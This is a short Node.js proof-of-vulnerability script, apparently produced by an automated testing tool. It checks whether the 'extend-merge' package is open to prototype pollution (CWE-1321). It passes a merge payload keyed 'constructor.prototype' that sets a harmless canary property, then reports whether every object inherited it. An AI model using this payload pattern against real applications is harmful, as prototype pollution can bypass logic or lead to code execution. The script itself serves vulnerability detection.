// Deterministic PoV (PBT backend) for CWE-1321 — key='constructor', proto_pollution_invariant.
// Rendered from the shrunk witness; no LLM, no random seed. Run: node pov.js
const mod = require("extend-merge");
const target = mod;
try { target({}, {"constructor": {"prototype": {"_dt_pov_canary": true}}}); } catch (e) {}
if (({})._dt_pov_canary === true) console.log("DELTATAINT_TRIGGERED");
else console.log("no_trigger");
